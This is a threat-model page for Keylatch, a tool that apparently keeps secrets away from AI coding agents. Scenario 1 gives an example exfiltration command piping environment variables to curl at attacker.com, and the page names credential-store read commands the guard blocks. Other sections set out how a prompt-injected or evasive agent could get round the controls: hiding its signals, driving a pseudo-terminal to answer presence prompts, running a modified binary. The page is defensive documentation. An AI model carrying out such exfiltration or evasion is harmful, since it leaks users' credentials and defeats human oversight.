---
title: Threat Model
description: What Keylatch protects against in each mode, what it does not, and the tests behind each claim.
---

# Threat Model

0.1.0 is a public testing release. It was reviewed by an automated security audit (an AI security-auditor agent), not by an independent security firm. [Known limitations](../known-limitations.md) lists what is not proven.

**In-user mode is not a boundary against an agent running as your own user.**
Everything Keylatch keeps on disk is readable by your account, so an agent with
a shell can read it or run a modified binary. In-user mode raises the cost and
removes the easy failures: no plaintext key, deny-by-default policy, a human at
a terminal for every privileged change, and an audit trail. It does not make a
same-user agent harmless. The boundary is the system broker, which holds every
key under a separate OS account on Linux, macOS and Windows. [Residual risk](residual-risk.md)
says, per platform and with and without the broker, what holds and what stays open.

## The promise

An agent running in any harness can never read environment variables, API keys
or secret-manager contents. It can use secrets only through brokered actions
(`run`, `run --action`, the gateway, minted credentials), under policy, with audit.

What that promise means depends on the mode:

| | In-user mode | System broker (Linux, macOS and Windows) |
|---|---|---|
| Where the keys live | the OS keyring, or under a passphrase; never a plaintext file unless the operator's config allows it | a separate OS account; nothing readable by yours |
| Who may use a connection | the caller kind its policy names; no policy means no access | the same, decided by the broker |
| Privileged changes | an interactive terminal no agent harness owns, plus the platform prompt where installed | a presence proof the broker verifies itself |
| What an agent can still do | read same-user files, run a modified binary, drive a pseudo-terminal it created | reach only the connections whose policy allows `agent` (or `host` if it hides), within their ceilings, audited |

## Attackers

Each "handled" claim links to the test that backs it. The attacker scenario
table ([`tests/harness/scenarios.go`](../../tests/harness/scenarios.go)) runs fake
agents against the built binary: rows still open are marked `wantLeak`, and each
blocked row that a unit test holds in place names that test (`policy-allow-everything`,
`wildcard-gateway-token`, `agent-gateway-token-for-llm-route`,
`ui-no-open-url-capture`).

| Attacker | In-user mode | System broker |
|---|---|---|
| Prompt-injected agent with a shell, any harness | **Not a boundary.** It is detected from positive signals, denied by default policy, and its shipped-CLI paths to privileged actions need presence; the hook blocks direct reads. A determined agent can still read same-user files or run a modified binary. | Handled: no key material is readable by its account, and privileged actions need presence it cannot produce. |
| Malicious tool output (indirect injection) | As above. | As above; gateway response labels and redaction stay defense in depth. |
| Same-user process that is not an agent (malware, a compromised dependency) | **Not handled.** | Handled as for the agent; classified `host`. |
| Stolen laptop, powered off | Handled when the key is in the OS keyring or under a passphrase. | Handled; bound to the TPM where there is one (Linux). |
| Compromised broker | n/a | Not handled (trusted computing base); minimized by hardening and a small surface. A compromised broker can start a run as any user it currently serves. |
| Root or administrator on the host | Not handled. | Not handled. |
| Malicious provider template | Handled: schema validation, a fail-closed SSRF allowlist, `allowed_command_prefixes`. | Same. |
| Remote web page against the UI | Handled: SameSite, CSRF, CSP, a one-time URL that only a terminal sees. | Same. |

## What in-user mode does stop

These are the easy failures it removes. None of them is a boundary against a
determined same-user process.

- **No plaintext key on disk.** Bootstrap puts the vault identity in the OS
  keyring or wraps the key under a passphrase typed on a terminal, and fails
  rather than writing a plaintext file. No flag and no environment variable can
  change that; only `allow_insecure_file_kek` in the operator's own config file
  can. Existing plaintext keys move with `keylatch config keys rotate`, which proves the
  new key before deleting the old one.
  Tests:
  [`TestBootstrapNeverWritesPlaintextKEK`](../../internal/bootstrap/kek_storage_test.go),
  [`TestBootstrap_EnvironmentCannotOptIntoPlaintext`](../../internal/bootstrap/kek_storage_test.go),
  [`TestPassphraseKEKRequiresTTY`](../../internal/cli/keys_cmd_test.go),
  [`TestRewrapRemovesIdentityFile`](../../internal/cli/keys_cmd_test.go),
  [`TestRewrapVerifiesBeforeDelete`](../../internal/cli/keys_cmd_test.go).
- **Deny by default, one decision point.** `run`, `run --action` and the gateway ask the
  same function; with no policy they deny. A caller kind a connection's policy
  does not name is denied, and a grant overrides a denial only if a human issued
  it with presence. See [policy](../policy.md).
  Tests:
  [`TestMissingPolicyDenies`](../../internal/policy/enforce/enforce_test.go),
  [`TestMissingPolicyDenies` (gateway)](../../internal/gateway/handler_policy_test.go),
  [`TestAgentAllowedOnlyUnderListedRuntimes`](../../internal/policy/enforce/enforce_test.go),
  [`TestCLIAndGatewayAgree`](../../internal/gateway/enforce_agree_test.go),
  [`TestGrantNeedsPresenceToOverride`](../../internal/policy/enforce/enforce_test.go),
  [`TestMatcherNoImplicitExtension`](../../internal/policy/match/match_test.go).
- **Caller kinds that environment variables cannot forge.** An agent that hides
  its signals is `host`, never `human` or `service`; `INVOCATION_ID` does not
  make a caller a service. A token minted for an agent keeps the gateway's agent
  route restrictions, and an edited token store cannot relax it.
  Tests:
  [`TestClassifyKinds`](../../internal/callerkind/callerkind_test.go),
  [`TestRunTokenCarriesCallerKind`](../../internal/runner/enforce_dispatch_test.go),
  [`TestStoreEditCannotRelaxAnAgentToken`](../../internal/gateway/token/caller_kind_test.go).
- **Privileged commands need a human.** `config restore`, `policy allow` and `policy deny`,
  `gateway token create` with any `--allow`, `config set` for policy, gateway,
  backend and guard keys, `ui` above the read scope and `config keys rotate`
  need an interactive terminal that no harness owns, plus polkit, Touch ID or
  the account password, or Windows Hello where available. No environment
  variable changes the outcome. `config backup` needs neither: the archive holds
  no secret value and no key material.
  Tests:
  [`TestRequireNeedsTTY`, `TestRequireDeniedByPlatform`, `TestNoEnvOverride`](../../internal/presence/presence_test.go),
  [`TestTokenCreateNeedsPresence`, `TestUIAdminNeedsPresence`, `TestConfigSetPolicyKeyNeedsPresence`, `TestGrantRevokeNeedsPresence`](../../internal/cli/presence_wiring_test.go),
  [`TestRestoreWithoutPresenceIsRefused`](../../internal/cli/cmd_restore_test.go),
  [`TestRewrapNeedsPresence`](../../internal/cli/keys_cmd_test.go),
  [`TestBackupCmdNeedsNoPresenceOrPassphrase`](../../internal/cli/cmd_backup_test.go).
- **The UI's one-time URL does not leak through captured output.** It goes to a
  terminal or the OS browser opener, never to a pipe.
  Test:
  [`TestUIURLNotPrintedWithoutTTY`](../../internal/cli/presence_wiring_test.go).
- **Env opt-outs are gone.** No environment variable relaxes a decision; raw
  credential exposure is refused without naming a way around it.
  Tests:
  [`TestRefusalHasNoBypassHint`, `TestNoEnvOptOutForUnverifiedSession`](../../internal/cli/presence_wiring_test.go).
- **Swapped or concurrently written secrets are caught.** Secret files carry the
  partition, path and version they were written for, and writers serialize across
  processes.
  Tests:
  [`TestAADPathMismatchRejected`, `TestFileBackendCrossProcessLock`](../../internal/backend/file/aad_lock_test.go).

## What it does not stop

- **Same-user reads.** The gateway signing key, the token store, the audit salt
  and the Bitwarden session sit in files your account can read, so an agent that
  reads them can forge gateway tokens, widen a stored token's use and recompute
  the audit chain. Moving them under keys the broker holds is what the broker is for.
- **Unlocked keyrings.** A keyring item is readable by other processes running as
  you while the keyring is unlocked. It keeps the key off disk, out of backups and
  out of file copies; it is not a boundary.
- **A terminal the agent created.** Presence checks that no agent harness is an
  ancestor of the process and that stdin and stderr are terminals. An agent that
  opens a pseudo-terminal through a process tree that hides the harness can answer
  the prompt. The platform prompt (polkit, Touch ID, Windows Hello) closes that
  where it is installed and the agent cannot drive it; hosts without one rely on
  the terminal check alone, which against a determined same-user agent is friction,
  not a boundary.
- **A modified binary or a changed configuration.** An agent can run its own build
  of Keylatch or edit files that the CLI trusts. Policy files are checked for
  owner and mode, not signed; the broker signs the policy it accepts.
- **The desktop sidecar's parent check.** `keylatchd --from-desktop-shell`
  serves the token-minting UI scope without a startup prompt only when its
  parent runs a file named `keylatch-app` in `keylatchd`'s own directory, read
  before and after the IPC key. This raises the bar; it is not a boundary,
  because same-user code can copy both binaries. What stops a same-user process
  is that issuing each token needs the platform prompt (refused under an agent
  ancestor), and approving requests needs presence at the broker.
- **Hidden agents are `host`, not blocked.** Policy should allow `host` only where
  an evasive agent at that policy's ceiling is acceptable. In in-user mode service
  classification is advisory; the broker enrolls services.
- **Backend credentials in the environment.** A backend session or token passed to
  a child process through its environment is visible to it.
- **The macOS keychain prompt for the vault identity has limits.** macOS asks
  for the login keychain password before any process reads the identity, and the dialog takes
  the password only, not Touch ID. It does not stop a process of your user that starts `keylatch`
  itself, or injects code into it: the release builds are unsigned and not hardened, so
  library injection is possible (unverified), and the dialog names keylatch, not the process that
  started it. Protection ends at the prompt: the identity then stays in keylatch's memory for the
  process lifetime, and the gateway holds it for as long as it runs. Each process asks once. When `keylatchd serve` runs
  on macOS or another Unix system, it is the one that asks, once for its lifetime, and the dialog names keylatchd. The
  first time it reads the identity, macOS also asks whether to allow keylatchd to use that keychain item, because an
  item trusts only the program that created it; choose Always Allow once. The commands it serves for a caller it
  classifies as human (`keylatch run`, `run --action`, `connection list` and `connection show`) read the vault through
  it and never hold the identity or a key derived from it. The commands it serves for an agent, host or service caller
  get no such store: they open the vault themselves, so the per-process dialog stays that caller's consent gate. The
  trade-off: a same-user process the daemon classifies as `human` has those reads served without a dialog of its own,
  the trust a placeholder run already gets from a running keylatchd. Windows is unchanged: there the served commands open
  the vault themselves.
  `keylatch doctor` reports an item whose password requirement was removed or that another
  program created, and `keylatch doctor --fix` re-protects, finishes or moves a vault identity only when
  its value opens the vault keyring, deletes a value that definitively fails it, and keeps and
  reports one it cannot check. The check shows the item matches the keyring on disk, not that it is
  authentic: a same-user process that rewrites the keyring, its reference and the item together is not
  detected, and a same-user process can still delete the item, which makes the vault report the
  identity as missing ([restoring it](../backup.md#restoring-the-vault-identity)). Over SSH the read
  of the vault identity fails at once and says: run this at the Mac, or there switch the vault to a
  passphrase with `keylatch config keys rotate --to passphrase`.

## The OS keychain

The [OS keychain](../vaults/os-keychain.md) keeps the secrets on the machine Keylatch runs on.

| | Protected at rest from | Same-user process | Sync, sharing, recovery |
|---|---|---|---|
| OS keychain | Other OS users, disk and backup theft, stray `.env` files | **Not protected on Linux and Windows:** any process of your user can read an unlocked Secret Service or Credential Manager. On macOS another program that reads an item triggers a prompt naming that program; **Always Allow** removes the protection for it | None. A config backup does not hold the values; losing the machine or the keychain loses them |

Unsigned macOS builds ask once per item for keychain access after an upgrade, because the access list follows the code signature; `keylatch doctor --fix` re-owns the items. The guard denies an agent's direct reads of these stores (`security find-generic-password`, `secret-tool lookup` and the PowerShell credential commands), which raises the cost of a leak but does not stop a determined same-user process.

## Scenario 1: exfiltration through a tool call

An agent, or a prompt injected into its context, runs `keylatch run`,
`env | curl https://attacker.com`, or reads `~/.keylatch/`.

Keylatch:
- refuses value-bearing verbs for agent and host callers, and
  refuses raw credential exposure whatever the detection says;
- gives agents brokered actions only: the gateway holds the provider key and sends
  it to the provider endpoint, and `run` injects it into a child process and
  redacts it from the output;
- blocks the direct commands with the agent-guard hook (`contrib/agent-guards/`),
  which is one layer of several, not the boundary.

Gap: detection reads signals the agent controls, so it can only tighten decisions,
never relax them. An agent with a shell can read files your account can read; see
the list above.

## Scenario 2: shell history leak

A credential supplied as a CLI argument, a command substitution or a shell-profile
export lands in `~/.bash_history`, `ps` output or session logs.

Keylatch never accepts a credential value as a positional argument: `connection add`
prompts on stdin or reads a `--provider-ref`; stored credentials are encrypted at
rest; the audit log records that a credential was used, never its value.

Gap: a value exported or pasted into the shell before `keylatch connection add` is in
the history. Use the interactive prompt or `--provider-ref`.

## Scenario 3: malicious provider template

A template carries a malicious `injection_rules` entry, an overridden
`allowed_command_prefixes` or a crafted `storage_path_tpl`.

Keylatch loads only the templates embedded in the binary. There is no user-installed
or community template loading in this release, so a template cannot be added on the
machine. Templates are validated against a strict JSON Schema on load and unknown
fields are rejected; `storage_path_tpl` is confined to the `~/.keylatch/` namespace;
`allowed_command_prefixes` is enforced for every `run`; and CI validates every
embedded template.

Gap: a well-formed but semantically malicious template that is merged into the
repository is accepted by the schema. Review of template changes is the control.

## The system broker

With the system broker installed, the keys, the secret store, the policy and the
audit log belong to the broker's account: `keylatch` on Linux, `_keylatch` on
macOS and `NT SERVICE\keylatch` on Windows. Clients reach it over
`/run/keylatch/broker.sock` on Linux, `/var/run/dev.keylatch.broker.sock` on macOS
and the pipe `\\.\pipe\keylatch-broker` on Windows. In-user mode stays available and is
described above; `keylatch doctor` reports which mode is active. The guides
([Linux](../guides/broker-linux.md), [macOS](../guides/broker-macos.md),
[Windows](../guides/broker-windows.md)) describe each platform, and
[Residual risk](residual-risk.md) says what each leaves open. The claims below
hold on every platform unless stated, and each links to the test that holds it.

| Claim | Tests |
|---|---|
| Each user's secrets live in their own partition, and a record moved to another user, path or version does not open. | [`TestPeerUIDPartitioning`](../../internal/brokerd/server_test.go), [`TestStoreAADChecked`](../../internal/backend/brokerstore/store_test.go) |
| Keys are never written unwrapped, sit in locked memory, and a master key rotation rewraps every key without re-encrypting a value. | [`TestHierarchyDerivations`](../../internal/brokerd/keys/keys_test.go), [`TestKeysMlocked`](../../internal/brokerd/keys/keys_test.go), [`TestBMKRotationRewraps`](../../internal/brokerd/keys/keys_test.go), [`TestRewrapKeepsCiphertext`](../../internal/backend/brokerstore/store_test.go) |
| A request from a process that is no longer the one that connected (a recycled PID) is refused; on Linux the peer's control group is read from the kernel. | [`TestPidReuseRejected`](../../internal/brokerd/peer_linux_test.go), [`TestCgroupResolved`](../../internal/brokerd/identity_test.go) |
| A privileged request without a presence proof is refused even from a client that skips the prompt; a proof is single use, bound to the request digest and the user, and expires. An agent session cannot ask. | [`TestPrivilegedRefusedWithoutProof`](../../internal/brokerd/presence_test.go), [`TestProofReplayRefused`](../../internal/brokerd/presence_test.go), [`TestProofBoundToDigest`](../../internal/brokerd/presence_test.go), [`TestPolkitSubjectIsPeer`](../../internal/brokerd/presence_test.go) |
| Policy the broker accepted is signed with its own key; a stored policy that is edited, added to or unsigned is ignored, the broker denies and records `security.block`; importing a bundle from another host needs presence. | [`TestPolicySignedOnAccept`](../../internal/brokerd/policy_test.go), [`TestTamperedPolicyIgnored`](../../internal/brokerd/policy_test.go), [`TestImportNeedsPresence`](../../internal/brokerd/policy_test.go) |
| Processes of a launcher-registered agent scope are `agent` without any environment signal. A process that moves out of the scope stays `agent` while it descends from the pinned launcher or was seen as an agent before; one that was never tied to the session is `host`, never `human` or `service`. | [`TestLaunchedAgentClassified`](../../internal/brokerd/sessions_test.go), [`TestEscapedProcessIsHostNotHuman`](../../internal/brokerd/sessions_test.go), [`TestAgentPeerFollowsPinnedAncestryOutOfTheScope`, `TestAgentPeerRemembersLostLineage`](../../internal/brokerd/sessions_scope_test.go), [`TestLinuxLaunchedAgentCannotLeaveItsScope`](../../tests/broker/scope_escape_linux_test.go) |
| A process classified `host`, including an agent that escaped its scope, gets no human-only action without a presence proof from the person at the machine. | [`TestMisclassifiedHostGainsNothingWithoutPresence`](../../tests/broker/misclassified_test.go) |
| Adopting an in-user install moves every secret and checks a keyed hash of each before revoking tokens and shredding key material; a mismatch leaves the in-user install untouched; export restores it. | [`TestBrokerInstallAndAdopt`](../../internal/brokerd/adopt_test.go), [`TestAdoptVerifiesKeyedHashes`](../../internal/brokerd/adopt_test.go), [`TestExportToUserRoundTrip`](../../internal/brokerd/adopt_test.go) |
| On Linux the service runs with a strict filesystem view, no capabilities, a system call filter and a score under 2.0 in `systemd-analyze security`; the socket is activated by systemd. | [`TestBrokerServiceIsHardened`](../../packaging/linux/units_test.go), [`TestBrokerdSystemdHardening`](../../tests/integration/broker_hardening_test.go) |
| The wire protocol decodes strictly and survives arbitrary input. | [`FuzzBrokerRequest`](../../internal/brokerapi/fuzz_test.go), [`FuzzControlFrame`](../../internal/control/fuzz_test.go), [`FuzzPeerIdentity`](../../internal/brokerd/identity_test.go) |

Values reach a command only through brokered runtimes: the gateway the broker hosts
for each user (the provider key is added by the broker, never handed to the child)
and the placeholder proxy. No client verb returns a stored value to a caller the
broker classifies as `agent` or `host`, and with no presence proof the broker
classifies nobody as `human`. How each platform recognises an agent, how presence is
asked and what a contained run leaves open are in [Residual risk](residual-risk.md)
and [Classification](classification.md).

Residual risks of the broker:

- **The broker is the trusted computing base.** A compromised `keylatchd`, or root
  on the host, defeats it. It is minimized by the hardening, locked memory, a
  non-dumpable process, one small socket protocol and fuzzing.
- **Presence is as strong as the platform prompt.** On Linux, polkit asks for the
  user's own password every time (`auth_self`, never retained); a host without
  polkit refuses privileged requests. Without the broker, the Linux prompt cannot
  name what it approves: the terminal shows that first, and the desktop app, which
  has no terminal, refuses. Cancel a prompt you did not just ask for.
- **An agent that hides is `host`.** It reaches only connections whose policy
  allows `host`, within their ceilings. Allow `host` only where that is acceptable.
- **Upstream keys that lived in your account before adoption** could have been
  read by a process of that account. Doctor lists them with "rotate recommended".
- **A Linux device root without a TPM** is protected by the host key alone; doctor warns.

## Gateway listener limits

The GitHub listener's repository list restricts only the git routes and
`/repos/{owner}/{repo}` routes. GraphQL and the other REST routes are limited by
what the GitHub App installation was granted, so grant the installation only what
the agent may use
([`internal/proxy/github.go`](../../internal/proxy/github.go)). A GitHub
Enterprise Server host on a private address needs the explicit
`allow_private_host` opt-in; loopback, link-local and metadata addresses stay
refused.

## What Keylatch can and cannot guarantee

The guarantee depends on what contains the agent.

| Deployment | The agent runs in its harness sandbox | The agent has an unrestricted shell as the same user |
|---|---|---|
| **Same-user install** | **Partial for gateway and typed-call use.** Values injected through the gateway or a typed call stay out of the child's environment and output. Keylatch installs no `denyRead`, and the Claude Code sandbox reads everywhere by default, so a sandboxed agent can read Keylatch state unless the harness denies it; `keylatch run --action` and `keylatch run` read the vault in-process, so denying that path breaks them. Remaining risk: misuse of capabilities the agent was granted. This holds only while Keylatch is not excluded from the sandbox. | **Not a boundary.** A same-user process can read same-user files and the unlocked OS keystore, can attach to processes where `ptrace` is permitted, and can replace the `keylatch` binary or edit hooks. Keylatch makes this a deliberate, detectable attack: detection tightens decisions, canaries flag exfiltration and the audit log records use. |

Recommended setup: keep the harness sandbox on, do not exclude `keylatch` from it (`keylatch doctor` checks this for Claude Code), use `keylatch run --action` and gateway runtimes for agents, install the exfiltration guard and enable canaries. Keylatch state stays readable to a sandboxed agent unless the harness denies it, so treat the sandbox as limiting what the agent can do, not as hiding the vault.

## What Keylatch does NOT defend against

| Threat | Why |
|--------|-----|
| **Compromised local OS (root access)** | Root can read any file, inspect process memory or replace the binaries. |
| **A same-user agent that is determined** | See the list above. In-user mode is defense in depth, not a boundary. |
| **Malicious daemon or CLI replacement** | If the binary is replaced before you verify it, verification cannot help. Verify after a fresh install. |
| **Supply-chain compromise before verification** | Cosign gives post-download assurance. Install from the official release and verify immediately. |
| **Memory scraping** | A process with `ptrace` access can read credential values in memory. Keylatch zeroes buffers after use but cannot stop every form of inspection. |
| **Keychain or system secret store vulnerabilities** | Keylatch relies on the operating system's credential storage. |
| **Network-layer exfiltration** | Outside `contained` mode, Keylatch does not block outbound connections made by a subprocess; an allowed command that exfiltrates over the network is not detected. A `contained` child has no route except the egress proxy and holds placeholders only. |
| **A user who approves everything** | Presence and approvals can be requested, not made wise. |

## Security model summary

Keylatch enforces these runtime properties (`keylatch help security` prints the model):

- Agents use secrets only through brokered actions, with the protection stated per mode above
- Every secret use is logged
- Revoking access is instant
- Approvals expire automatically
- The raw credential is sent only to the allowlisted provider endpoint

For release verification, see [Verifying releases](../verifying-releases.md).
